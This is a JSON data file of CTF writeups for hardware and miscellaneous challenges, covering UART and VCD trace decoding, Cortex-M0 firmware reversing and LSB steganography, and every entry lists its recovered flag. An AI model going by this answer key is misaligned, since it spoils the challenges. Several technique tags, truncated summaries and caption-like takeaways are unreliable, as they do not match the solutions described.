line == '1d':\n        d_events.append((t, int(line[0])))\n\nbit_t = 42633015  # ps per bit (~23,456 baud)\nbits = []\nfor i in range(len(d_events) - 1):\n    val = d_events[i][1]\n    count = (d_events[i + 1][0] - d_events[i][0]) // bit_t\n    bits.append(str(val) * count)\nbitstr = ''.join(bits) + str(d_events[-1][1])\n\n# Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1)\nframes = []\ni = 0\nwhile i < len(bitstr):\n    if bitstr[i] == '0':\n        data = bitstr[i + 1:i + 9]\n        assert bitstr[i + 9] == '1'\n        frames.append(int(data[::-1], 2))\n        i += 10\n    else:\n        i += 1\n\n# Group into 3-byte packets [index, payload, checksum] and filter valid ones\nvalid = {}\nfor k in range(0, len(frames), 3):\n    idx, payload, chk = frames[k], frames[k + 1], frames[k + 2]\n    if (idx ^ payload) == chk:\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}\n```\n\n## Takeaway\n1. Official category name for `dead air` (not included in the pasted challenge prompt; inferred as `Hardware / Forensics / Misc`). 3.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/dead%20air",
    "artifactLabel": "artifacts/Hardware/dead air/",
    "artifactFiles": [
      "handout (1).zip",
      "solve.py",
      "solver-output.txt",
      "uart-output.txt"
    ]
  },
  {
    "id": "hardware-emergency-interlock",
    "slug": "emergency-interlock",
    "title": "Emergency Interlock",
    "category": "Hardware",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{0n3_m0r3_h34r78347}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "RANSAC",
      "VCD / Logic Trace",
      "DSP / Audio"
    ],
    "summary": "Approach-First Hardware & Cryptographic Forensics: CONTROL4 10-Module VCD Calibration, Even-Parity Framing & 21-Page NOTES4 HMAC-SHA256 Chain",
    "objective": "Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd). An approach-first workflow separates physical-layer VCD bus recovery from the chained cryptographic notebook: (1) Stage 0 (CONTROL4 VCD Decoding) parses clk/valid/reset/cal/module/line waveforms across modules 0..9, calibrates...",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.",
    "approach": "Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads. Per-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page. Non-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.",
    "keySteps": [
      "Executive Summary: Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd)",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.",
      "Lessons Learned: Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before"
    ],
    "codeSnippet": "",
    "takeaway": "Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Emergency Interlock"
      }
    ],
    "markdown": "# Emergency Interlock\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, DSP / Audio\n\n## Challenge Description\n> Approach-First Hardware & Cryptographic Forensics: CONTROL4 10-Module VCD Calibration, Even-Parity Framing & 21-Page NOTES4 HMAC-SHA256 Chain\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nEmergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd). An approach-first workflow separates physical-layer VCD bus recovery from the chained cryptographic notebook: (1) Stage 0 (CONTROL4 VCD Decoding) parses clk/valid/reset/cal/module/line waveforms across modules 0..9, calibrates...\n\n**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.\n\n## Step-by-Step Approach / Exploit / Math\nPer-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads. Per-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page. Non-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.\n\n1. Executive Summary: Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd)\n2. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.\n3. Lessons Learned: Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before\n\n## Verified Flag\n```text\nBYPASS_CTF{0n3_m0r3_h34r78347}\n```\n\n## Takeaway\nPer-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.\n"
  },
  {
    "id": "hardware-feral-circuit",
    "slug": "feral-circuit",
    "title": "Feral Circuit",
    "category": "Hardware",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}",
    "techniques": [
      "VCD / Logic Trace",
      "DSP / Audio"
    ],
    "summary": "Approach-First Hardware & Cryptographic Transport Analysis: VCD Scope Triage, Fault-Tolerant Bus Calibration, CRC32 Dispatch Recovery & 55-Record Chained FWR3 Archive",
    "objective": "Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1.",
    "triage": "Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.",
    "approach": "Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract. 2.",
    "keySteps": [
      "Approach-First Methodology & Architecture: Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus.",
      "VCD Scope Triage & CONTROL Contract: Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact...",
      "Step-by-Step Technical Walkthrough: 4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples)",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Feral Circuit"
      }
    ],
    "markdown": "# Feral Circuit\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** VCD / Logic Trace, DSP / Audio\n\n## Challenge Description\n> Approach-First Hardware & Cryptographic Transport Analysis: VCD Scope Triage, Fault-Tolerant Bus Calibration, CRC32 Dispatch Recovery & 55-Record Chained FWR3 Archive\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nFeral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1.\n\n**Recon & Observations:** Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.\n\n## Step-by-Step Approach / Exploit / Math\nFeral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract. 2.\n\n1. Approach-First Methodology & Architecture: Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus.\n2. VCD Scope Triage & CONTROL Contract: Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact...\n3. Step-by-Step Technical Walkthrough: 4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples)\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.\n\n## Verified Flag\n```text\nBYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.\n"
  },
  {
    "id": "hardware-firefly-pager",
    "slug": "firefly-pager",
    "title": "Firefly Pager",
    "category": "Hardware",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}",
    "techniques": [
      "RSA",
      "VCD / Logic Trace",
      "ELF / Binary RE"
    ],
    "summary": "A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside prod",
    "objective": "A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code. Another routine, sitting right next to it and just as polished, produces nothing that is ever sent anywhere -- but it looks exactly like the real thing if you stop reading too early.",
    "triage": "Analyzed provided Hardware artifacts.",
    "approach": "#### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`.",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeups: > > File Naming Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` file in the workspace already contains the recovered writeup for a separate...",
      "1. firefly pager: Points: 150 Author: Jack Sparrow",
      "Challenge Description: > A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine i",
      "Solution: #### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The ch",
      "0x0018(r0=&s[0], r1=&s[1], r2=&s[2], r3=&s[3]): s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 16) s[2] = (s[2] + s[3]) & M s[1] = rotl(s[2] ^ s[1], 12) s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0]..."
    ],
    "codeSnippet": "0008: f000 f876  bl      0x00f8\n000c: e7fe       b       0x000c\n...\n0010: 2320       movs    r3, #0x20          ; rotl(r0, r1) helper\n0012: 1a5b       subs    r3, r3, r1\n0014: 41d8       rors    r0, r3\n0016: 4770       bx      lr\n...\n0078: b510       push    {r4, lr}           ; decoy XOR routine (reads @0x0164, len 0x1c)\n...\n0098: b57f       push    {r0, r1, r2, r3, r4, r5, r6, lr}  ; real ARX stream cipher\n...\n00f8: b530       push    {r4, r5, lr}       ; main()\n...\n0128: a901       add     r1, sp, #0x4       ; decoy output -> sp+0x4 (unused)\n012a: ad08       add     r5, sp, #0x20      ; keystream buffer -> sp+0x20\n012c: f7ff ffa4  bl      0x0078\n0130: 0029       lsls    r1, r5, #0\n0132: 0020       lsls    r0, r4, #0\n0134: f7ff ffb0  bl      0x0098\n0138: 2300       movs    r3, #0x0\n013a: 4c09       ldr     r4, [pc, #0x24]  ; @0x0160 = 0x00000180\n013c: a911       add     r1, sp, #0x44      ; decrypted flag -> sp+0x44\n013e: 5d1a       ldrb    r2, [r3, r4]\n0140: 5ce8       ldrb    r0, [r5, r3]\n0142: 4042       eors    r2, r0\n0144: 545a       strb    r2, [r3, r1]\n0146: 3301       adds    r3, #0x1\n0148: 2b21       cmp     r3, #0x21\n014a: d1f8       bne     0x013e\n014c: 2280       movs    r2, #0x80\n014e: 2300       movs    r3, #0x0\n0150: 05d2       lsls    r2, r2, #23        ; r2 = 0x40000000\n0152: 5cc8       ldrb    r0, [r1, r3]       ; read from sp+0x44\n0154: 3301       adds    r3, #0x1\n0156: 6010       str     r0, [r2, #0x0]     ; transmit byte to 0x40000000\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "- Official Challenge Category: Not explicitly stated in the original challenge prompt (classified here as Reverse Engineering based on the firmware analysis task).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Pager"
      }
    ],
    "markdown": "# Firefly Pager\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, VCD / Logic Trace, ELF / Binary RE\n\n## Challenge Description\n> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside prod\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Hardware/firefly page/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/firefly%20page)\n- **Key Artifacts:** `handout.zip`, `inspect_firmware.py`, `show_callgraph.py`, `solve.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nA courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code. Another routine, sitting right next to it and just as polished, produces nothing that is ever sent anywhere -- but it looks exactly like the real thing if you stop reading too early.\n\n**Recon & Observations:** Analyzed provided Hardware artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`.\n\n1. BYPASS CTF 2026 — Recovered Technical Writeups: > > File Naming Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` file in the workspace already contains the recovered writeup for a separate...\n2. 1. firefly pager: Points: 150 Author: Jack Sparrow\n3. Challenge Description: > A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine i\n4. Solution: #### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The ch\n5. 0x0018(r0=&s[0], r1=&s[1], r2=&s[2], r3=&s[3]): s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 16) s[2] = (s[2] + s[3]) & M s[1] = rotl(s[2] ^ s[1], 12) s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0]...\n\n## Key Commands / Script\n```python\n0008: f000 f876  bl      0x00f8\n000c: e7fe       b       0x000c\n...\n0010: 2320       movs    r3, #0x20          ; rotl(r0, r1) helper\n0012: 1a5b       subs    r3, r3, r1\n0014: 41d8       rors    r0, r3\n0016: 4770       bx      lr\n...\n0078: b510       push    {r4, lr}           ; decoy XOR routine (reads @0x0164, len 0x1c)\n...\n0098: b57f       push    {r0, r1, r2, r3, r4, r5, r6, lr}  ; real ARX stream cipher\n...\n00f8: b530       push    {r4, r5, lr}       ; main()\n...\n0128: a901       add     r1, sp, #0x4       ; decoy output -> sp+0x4 (unused)\n012a: ad08       add     r5, sp, #0x20      ; keystream buffer -> sp+0x20\n012c: f7ff ffa4  bl      0x0078\n0130: 0029       lsls    r1, r5, #0\n0132: 0020       lsls    r0, r4, #0\n0134: f7ff ffb0  bl      0x0098\n0138: 2300       movs    r3, #0x0\n013a: 4c09       ldr     r4, [pc, #0x24]  ; @0x0160 = 0x00000180\n013c: a911       add     r1, sp, #0x44      ; decrypted flag -> sp+0x44\n013e: 5d1a       ldrb    r2, [r3, r4]\n0140: 5ce8       ldrb    r0, [r5, r3]\n0142: 4042       eors    r2, r0\n0144: 545a       strb    r2, [r3, r1]\n0146: 3301       adds    r3, #0x1\n0148: 2b21       cmp     r3, #0x21\n014a: d1f8       bne     0x013e\n014c: 2280       movs    r2, #0x80\n014e: 2300       movs    r3, #0x0\n0150: 05d2       lsls    r2, r2, #23        ; r2 = 0x40000000\n0152: 5cc8       ldrb    r0, [r1, r3]       ; read from sp+0x44\n0154: 3301       adds    r3, #0x1\n0156: 6010       str     r0, [r2, #0x0]     ; transmit byte to 0x40000000\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}\n```\n\n## Takeaway\n- Official Challenge Category: Not explicitly stated in the original challenge prompt (classified here as Reverse Engineering based on the firmware analysis task).\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/firefly%20page",
    "artifactLabel": "artifacts/Hardware/firefly page/",
    "artifactFiles": [
      "handout.zip",
      "inspect_firmware.py",
      "show_callgraph.py",
      "solve.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "hardware-the-last-witness",
    "slug": "the-last-witness",
    "title": "The Last Witness",
    "category": "Hardware",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "RANSAC",
      "VCD / Logic Trace",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Embedded Hardware Forensics: 27C256 EPROM Pin Unscrambling, 8051 Firmware Reversing, VCD Duplicate-Frame Root-Cause Analysis & BBSRAM GF(2) Reconstruction",
    "objective": "The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt).",
    "triage": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records. Inverting the slot permutation ((serial_lo * 0x1D) + 0x13) & 0x3F and byte permutation (0x16A0) extracts 4 complete 8-sample groups (32 samples total).",
    "keySteps": [
      "Executive Summary: The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, sco",
      "VCD Decoding & Duplicate-Frame Contradiction Root Cause: Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames.",
      "BBSRAM Solving & SHA-256 Packing Breakdown: Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 =...",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Last Witness"
      }
    ],
    "markdown": "# The Last Witness\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, Heap / ROP Pwn\n\n## Challenge Description\n> Approach-First Embedded Hardware Forensics: 27C256 EPROM Pin Unscrambling, 8051 Firmware Reversing, VCD Duplicate-Frame Root-Cause Analysis & BBSRAM GF(2) Reconstruction\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nThe Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt).\n\n**Recon & Observations:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Step-by-Step Approach / Exploit / Math\nSolving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records. Inverting the slot permutation ((serial_lo * 0x1D) + 0x13) & 0x3F and byte permutation (0x16A0) extracts 4 complete 8-sample groups (32 samples total).\n\n1. Executive Summary: The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, sco\n2. VCD Decoding & Duplicate-Frame Contradiction Root Cause: Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames.\n3. BBSRAM Solving & SHA-256 Packing Breakdown: Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 =...\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.\n\n## Verified Flag\n```text\nBYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "miscellaneous-butter-fly",
    "slug": "butter-fly",
    "title": "Butter+Fly",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{YOu_GOt_FlaG}",
    "techniques": [
      "RSA",
      "LSB / Stego",
      "ELF / Binary RE",
      "Geolocation / OSINT"
    ],
    "summary": "The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and",
    "objective": "The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood. > > But what sat on that wire was never only what the eye can see.",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and inspecting the interleaved RGB least-significant-bit (LSB) plane reveals the hidden null-terminated ASCII flag embedded across the boundary between the first two strips.",
    "keySteps": [
      "1. Butter+Flyyy: - Points: 150 - Author: Jack Sparrow - Flag Format: `BYPASS_CTF{...}`",
      "Challenge Description: > The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke a",
      "Solution: #### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image",
      "Stitch left-to-right into a single 1344x756 image: stitched = Image.new('RGB', (sum(im.width for im in imgs), imgs[0].height)) x = 0 for im in imgs: stitched.paste(im, (x, 0)) x += im.width...",
      "Extract interleaved RGB LSB stream (row-major, MSB-first bit packing): im = np.array(stitched) bits = (im & 1).flatten() data = np.packbits(bits, bitorder='big').tobytes() off =..."
    ],
    "codeSnippet": "i.png: size=282991, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 20742), ('IEND', 0)], trailing=0\n   am.png: size=238292, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 41591), ('IEND', 0)], trailing=0\n   a.png: size=268101, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 5852), ('IEND', 0)], trailing=0\n   good.png: size=231669, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 34968), ('IEND', 0)], trailing=0\n   boy.png: size=300766, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 38517), ('IEND', 0)], trailing=0\n   Saved stitched.png: (1344, 756)",
    "takeaway": "2. Official Challenge Category for `Butter+Flyyy`: The original prompt included the title, point value (`150`), author (`Jack Sparrow`), and description, but not the official scoreboard category label (documented here as `Forensics / Steganography`). 5.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Butter+Fly"
      }
    ],
    "markdown": "# Butter+Fly\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Geolocation / OSINT\n\n## Challenge Description\n> The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/butter+fly/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/butter%2Bfly)\n- **Key Artifacts:** `butterflyy.zip`, `inspection-output.txt`, `solve.py`, `solver-output.txt`, `stitched.png`\n\n## Challenge Overview & Key Insight\nThe cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood. > > But what sat on that 